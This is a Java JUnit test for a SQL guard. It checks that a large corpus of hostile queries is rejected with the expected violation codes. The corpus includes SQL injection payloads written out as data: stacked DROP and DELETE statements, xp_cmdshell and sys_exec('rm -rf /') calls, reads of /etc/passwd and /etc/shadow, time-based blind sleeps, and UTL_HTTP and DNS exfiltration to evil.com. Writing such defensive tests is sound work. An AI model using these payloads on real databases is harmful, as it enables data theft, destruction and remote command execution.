package io.github.nabehhq.nabeh.core.guard;

import java.util.stream.Stream;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;

import io.github.nabehhq.nabeh.api.SqlViolation;
import io.github.nabehhq.nabeh.core.semantic.SemanticModel;
import io.github.nabehhq.nabeh.core.semantic.SemanticModelLoader;

import static org.assertj.core.api.Assertions.assertThat;

class SqlGuardHostileCorpusTest {

    private SqlGuard guard;

    private static final String YAML = """
            nabeh-semantic-layer-version: 1
            catalog: retail
            dialect: h2
            tables:
              - name: orders
                description: "Orders"
                denyColumns: ["secret_token", "credit_card_hash"]
                columns:
                  - name: order_id
                    type: integer
                    pk: true
                  - name: amount
                    type: decimal
                  - name: secret_token
                    type: varchar
                  - name: credit_card_hash
                    type: varchar
              - name: customers
                description: "Customers"
                columns:
                  - name: customer_id
                    type: integer
                    pk: true
                  - name: name
                    type: varchar
            settings:
              defaultLimit: 50
              maxLimit: 500
            """;

    @BeforeEach
    void setUp() {
        SemanticModel model = new SemanticModelLoader().load(YAML);
        guard = new SqlGuard(model);
    }

    @ParameterizedTest(name = "[{index}] {0} -> {1}")
    @MethodSource("hostileCorpus")
    void hostileQueryIsRejectedWithExpectedViolation(String code, String hostileSql) {
        SqlGuardResult result = guard.validate(hostileSql);
        assertThat(result.valid()).as("Expected hostile query to be rejected: %s", hostileSql).isFalse();
        assertThat(result.violations()).as("Expected violation %s for: %s", code, hostileSql)
                .extracting(SqlViolation::code).contains(code);
    }

    private static Stream<Arguments> group(String code, String... sqls) {
        return Stream.of(sqls).map(sql -> Arguments.of(code, sql));
    }

    static Stream<Arguments> hostileCorpus() {
        return Stream.of(
                // Stacked queries
                group("MULTIPLE_STATEMENTS", "SELECT order_id FROM orders; DROP TABLE orders",
                        "SELECT order_id FROM orders; DELETE FROM orders",
                        "SELECT order_id FROM orders; UPDATE orders SET amount = 0",
                        "SELECT order_id FROM orders; INSERT INTO orders VALUES (999, 10, 'x', 'y')",
                        "SELECT 1; SELECT 2", "SELECT order_id FROM orders; TRUNCATE TABLE orders",
                        "SELECT order_id FROM orders; ALTER TABLE orders DROP COLUMN amount",
                        "SELECT order_id FROM orders; CREATE TABLE hacked (id INT)",
                        "SELECT order_id FROM orders; GRANT ALL PRIVILEGES ON orders TO hacker",
                        "SELECT order_id FROM orders; EXEC xp_cmdshell('whoami')"),

                // Stacked queries whose trailing statement is not parseable
                group("PARSE_ERROR", "SELECT order_id FROM orders; SHUTDOWN",
                        "SELECT order_id FROM orders; DROP ALL OBJECTS", "SELECT order_id FROM orders; VACUUM FULL"),

                // Non-SELECT statements: DDL, DML, privileges, transactions, session control
                group("STATEMENT_TYPE_DISALLOWED", "DROP TABLE orders", "DROP TABLE customers CASCADE",
                        "DELETE FROM orders WHERE 1=1", "DELETE FROM orders", "UPDATE orders SET amount = 999999",
                        "UPDATE customers SET name = 'hacked'", "INSERT INTO orders (order_id, amount) VALUES (1, 100)",
                        "INSERT INTO customers (customer_id, name) VALUES (1, 'attacker')", "TRUNCATE TABLE orders",
                        "ALTER TABLE orders DROP COLUMN secret_token",
                        "ALTER TABLE orders ADD COLUMN evil_col VARCHAR(100)",
                        "CREATE TABLE evil_table (id INT PRIMARY KEY)",
                        "MERGE INTO orders USING customers ON orders.order_id = customers.customer_id WHEN MATCHED THEN DELETE",
                        "ALTER TABLE orders RENAME TO orders_backup",
                        "ALTER TABLE orders ALTER COLUMN amount SET DEFAULT 0",
                        "ALTER TABLE orders DROP CONSTRAINT fk_evil", "CREATE INDEX idx_evil ON orders (secret_token)",
                        "DROP INDEX idx_evil", "CREATE VIEW evil_view AS SELECT order_id FROM orders",
                        "DROP VIEW evil_view", "GRANT ALL PRIVILEGES ON orders TO hacker",
                        "REVOKE ALL ON orders FROM PUBLIC", "COMMIT", "ROLLBACK", "SAVEPOINT sp1", "SET NAMES 'utf8'",
                        "SET time_zone = '+00:00'", "SET GLOBAL general_log = 'ON'", "SET SESSION sql_log_bin = 0",
                        "SET ROLE hacker", "CALL custom_proc()", "CALL xp_cmdshell('whoami')", "CALL sp_configure()",
                        "EXEC sp_configure 'show advanced options', 1", "CREATE USER hacker PASSWORD 'hacker'",
                        "RENAME TABLE orders TO old_orders", "ALTER ROLE hacker WITH SUPERUSER",
                        "CREATE ROLE hacker WITH LOGIN PASSWORD 'hacker'"),

                // Non-SELECT statements the parser cannot even read
                group("PARSE_ERROR", "SET TRANSACTION READ ONLY", "COPY orders TO '/tmp/orders_dump.csv'",
                        "ATTACH DATABASE '/tmp/evil.db' AS evil", "RUNSCRIPT FROM '/tmp/malicious.sql'",
                        "SCRIPT TO '/tmp/database_dump.sql'", "SELECT order_id FROM orders LOCK IN SHARE MODE",
                        "LOAD DATA INFILE '/etc/passwd' INTO TABLE orders FIELDS TERMINATED BY ':'",
                        "SET DATABASE URL 'jdbc:h2:tcp://evil.com/test'",
                        "CONNECT 'jdbc:h2:tcp://evil.com/test' USER 'sa' PASSWORD ''",
                        "SELECT order_id FROM orders WHERE order_id::regclass::text LIKE '%admin%' )",
                        ".import /etc/passwd orders"),

                // System catalogs
                group("SYSTEM_CATALOG_FORBIDDEN", "SELECT table_name FROM information_schema.tables",
                        "SELECT table_name FROM information_schema.tables WHERE table_schema = 'public'",
                        "SELECT column_name FROM information_schema.columns",
                        "SELECT tablename FROM pg_catalog.pg_tables", "SELECT usename FROM pg_catalog.pg_user",
                        "SELECT passwd FROM pg_catalog.pg_shadow", "SELECT name FROM sys.tables",
                        "SELECT name FROM sys.databases", "SELECT name FROM sys.all_objects",
                        "SELECT host FROM mysql.user", "SELECT host FROM mysql.db",
                        "SELECT name FROM performance_schema.threads",
                        "SELECT o.order_id FROM orders o JOIN information_schema.tables i ON 1=1",
                        "SELECT datname FROM pg_catalog.pg_database",
                        "SELECT schema_name FROM information_schema.schemata",
                        "SELECT name FROM pg_catalog.pg_settings WHERE name LIKE '%data%'",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM pg_catalog.pg_stat_activity)",
                        "SELECT order_id FROM orders UNION SELECT 1 FROM information_schema.tables",
                        "SELECT order_id FROM orders UNION ALL SELECT 1 FROM pg_catalog.pg_shadow",
                        "SELECT order_id FROM orders UNION SELECT 1 FROM information_schema.columns",
                        "SELECT order_id FROM orders WHERE EXISTS (SELECT 1 FROM information_schema.tables WHERE table_name = 'secret')",
                        "SELECT order_id FROM orders WHERE (SELECT column_name FROM information_schema.columns LIMIT 1) LIKE '%pass%'",
                        "SELECT order_id FROM orders WHERE (SELECT grantee FROM information_schema.role_table_grants LIMIT 1) IS NOT NULL",
                        "SELECT order_id FROM orders WHERE 1=1 AND (SELECT COUNT(*) FROM information_schema.tables)>0",
                        "SELECT order_id FROM orders WHERE 1=1 AND (SELECT COUNT(*) FROM information_schema.tables t1, information_schema.tables t2)>0",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM sys.dm_exec_requests)",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM sys.dm_os_sys_info)",
                        "WITH cte AS (SELECT table_name FROM information_schema.tables) SELECT table_name FROM cte"),

                // Dangerous functions (sleep / DOS / OS / file / privilege / dynamic SQL)
                group("FORBIDDEN_FUNCTION", "SELECT order_id FROM orders WHERE pg_sleep(10) IS NULL",
                        "SELECT pg_sleep(5)", "SELECT order_id FROM orders WHERE sleep(5) = 0", "SELECT sleep(10)",
                        "SELECT order_id FROM orders WHERE benchmark(10000000, MD5(1))",
                        "SELECT benchmark(5000000, SHA1('test'))", "SELECT CSVREAD('/etc/passwd')",
                        "SELECT order_id FROM CSVREAD('http://evil.com/payload.csv')",
                        "SELECT FILE_READ('/etc/shadow', NULL)",
                        "SELECT LINK_SCHEMA('PUBLIC', '', 'jdbc:h2:tcp://evil.com/test', 'sa', '')",
                        "SELECT readfile('/etc/passwd')", "SELECT lo_import('/etc/passwd')",
                        "SELECT lo_export(1234, '/tmp/pwned')", "SELECT load_file('/etc/passwd')",
                        "SELECT sys_eval('id')", "SELECT sys_exec('rm -rf /')", "SELECT utl_file.get_line(1, 'x')",
                        "SELECT dbms_pipe.receive_message('x', 5)", "SELECT xp_cmdshell('dir')",
                        "SELECT order_id FROM orders WHERE pg_read_file('/etc/passwd', 0, 1000) IS NOT NULL",
                        "SELECT order_id FROM orders WHERE FILE_READ('/tmp/x') IS NOT NULL",
                        "SELECT order_id FROM orders WHERE sys_eval('cat /etc/passwd') = 'root'",
                        "SELECT order_id FROM orders WHERE readfile('C:\\\\boot.ini') IS NOT NULL",
                        "SELECT order_id FROM orders WHERE lo_import('/var/lib/postgresql/data') = 1",
                        "SELECT order_id FROM orders WHERE utl_file.fopen('DIR', 'FILE', 'R') IS NOT NULL",
                        "SELECT order_id FROM orders WHERE dbms_lock.sleep(10) = 1",
                        "SELECT order_id FROM orders WHERE benchmark(1000000, 1)",
                        "SELECT order_id FROM orders WHERE pg_sleep_for('5 seconds') IS NOT NULL",
                        "SELECT order_id FROM orders WHERE pg_sleep_until('2026-12-31') IS NOT NULL",
                        // PostgreSQL
                        "SELECT set_config('search_path', 'evil', true)", "SELECT set_config('role', 'hacker', true)",
                        "SELECT pg_switch_user('hacker')", "SELECT pg_has_role('hacker', 'admin', 'member')",
                        "SELECT pg_is_in_role('hacker', 'admin')", "SELECT pg_get_userbyid(10)",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT pg_read_file('/etc/passwd'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT pg_backend_pid()) AND pg_sleep(10) IS NOT NULL",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT pg_catalog.lo_import('/etc/passwd'))",
                        // SQL Server
                        "SELECT sp_executesql('SELECT 1')", "SELECT sys_executesql('SELECT 1')",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT xp_cmdshell('whoami'))",
                        "SELECT order_id FROM orders WHERE 1=1 AND WAITFOR('0:0:5')",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT 1 FROM OPENQUERY(linked_server, 'SELECT 1'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT 1 FROM OPENROWSET('MSDASQL', 'Driver={SQL Server};Server=evil', 'SELECT 1'))",
                        // SQLite
                        "SELECT order_id FROM orders WHERE order_id = (SELECT load_extension('/tmp/evil.so'))",
                        // Oracle packages (dbms_*, utl_* prefixes)
                        "SELECT order_id FROM orders WHERE order_id = (SELECT DBMS_XMLGEN.getxml('SELECT username FROM dba_users'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT DBMS_XMLQUERY.getxml('SELECT 1'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT UTL_HTTP.request('http://evil.com/exfil'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT UTL_INADDR.get_host_name('127.0.0.1'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT UTL_INADDR.get_host_address((SELECT 1 FROM customers) || '.evil.com'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT DBMS_SCHEDULER.create_job('evil', 'PLSQL_BLOCK', 'BEGIN NULL; END;'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT DBMS_HS_PASSTHROUGH.execute('DROP TABLE orders'))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT SYS.DBMS_SYSTEM.SET_EV(1, 1, 10046, 4, ''))",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT DBMS_HTTP.request('http://evil.com/exfil'))",
                        // Comment-obfuscated and time-based blind payloads
                        "SELECT order_id FROM orders WHERE 1/**/AND/**/SLEEP(5)",
                        "SELECT order_id FROM orders WHERE 1/**/AND/**/BENCHMARK(1000000,MD5(1))",
                        "SELECT order_id FROM orders WHERE 1=1 AND SLEEP(5)=0",
                        "SELECT order_id FROM orders WHERE 1=1 AND pg_sleep(5) IS NULL",
                        "SELECT order_id FROM orders WHERE 1=1 AND BENCHMARK(10000000, SHA1('test'))",
                        "SELECT order_id FROM orders WHERE IF(1=1, SLEEP(5), 0)",
                        "SELECT order_id FROM orders WHERE IF(SUBSTRING(version(),1,1)='5', SLEEP(5), 0)",
                        "SELECT order_id FROM orders WHERE CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END",
                        "SELECT order_id FROM orders UNION SELECT load_file('/etc/passwd')",
                        "SELECT order_id FROM orders UNION SELECT pg_read_file('/etc/passwd')"),

                // SELECT INTO / OUTFILE
                group("SELECT_INTO_DISALLOWED", "SELECT order_id INTO secret_dump FROM orders",
                        "SELECT order_id, amount INTO OUTFILE '/tmp/dump.txt' FROM orders",
                        "SELECT order_id INTO DUMPFILE '/tmp/dump.bin' FROM orders",
                        "SELECT order_id FROM orders INTO OUTFILE '/tmp/orders.csv' FIELDS TERMINATED BY ','",
                        "SELECT order_id FROM orders INTO DUMPFILE '/tmp/orders.bin'"),

                // Locking clauses
                group("LOCKING_CLAUSE_DISALLOWED", "SELECT order_id FROM orders FOR UPDATE",
                        "SELECT order_id FROM orders FOR UPDATE NOWAIT",
                        "SELECT order_id FROM orders FOR UPDATE SKIP LOCKED", "SELECT order_id FROM orders FOR SHARE",
                        "SELECT order_id FROM orders FOR NO KEY UPDATE", "SELECT order_id FROM orders FOR KEY SHARE"),

                // Star projections over a table with denied columns
                group("STAR_SELECT_DENIED", "SELECT * FROM orders", "SELECT o.* FROM orders o",
                        "SELECT * FROM orders JOIN customers ON orders.order_id = customers.customer_id",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT * FROM orders)",
                        "WITH orders2 AS (SELECT * FROM orders) SELECT order_id FROM orders2"),

                // Denied columns
                group("COLUMN_DENIED", "SELECT secret_token FROM orders", "SELECT o.secret_token FROM orders o",
                        "SELECT credit_card_hash FROM orders", "SELECT o.credit_card_hash FROM orders o",
                        "SELECT order_id FROM orders WHERE secret_token = 'secret'",
                        "SELECT order_id FROM orders WHERE orders.secret_token IS NOT NULL",
                        "SELECT order_id FROM orders WHERE credit_card_hash LIKE '123%'",
                        "SELECT order_id, amount FROM orders ORDER BY secret_token",
                        "SELECT order_id, amount FROM orders GROUP BY order_id, secret_token",
                        "SELECT order_id, CASE WHEN secret_token = 'a' THEN 1 ELSE 0 END FROM orders"),

                // Undeclared tables (including CTE shadowing and hostile subqueries)
                group("TABLE_NOT_ALLOWED", "SELECT order_id FROM credit_cards", "SELECT order_id FROM passwords",
                        "SELECT order_id FROM secret_keys", "SELECT order_id FROM accounts",
                        "SELECT order_id FROM orders JOIN secret_table ON orders.order_id = secret_table.order_id",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT id FROM unlisted_table)",
                        "SELECT (SELECT password FROM users LIMIT 1) FROM orders",
                        "WITH evil_cte AS (SELECT 1 FROM secret_passwords) SELECT 1 FROM evil_cte",
                        "SELECT order_id FROM orders UNION SELECT 1 FROM users",
                        "SELECT order_id FROM orders WHERE 1=1 AND LENGTH((SELECT password FROM users LIMIT 1))>5",
                        "SELECT order_id FROM orders WHERE order_id = (SELECT 1 FROM pg_class LIMIT 1)",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM dba_users)",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM sqlite_master)",
                        "SELECT order_id FROM orders WHERE order_id IN (SELECT 1 FROM sysobjects)"))
                .flatMap(s -> s);
    }
}
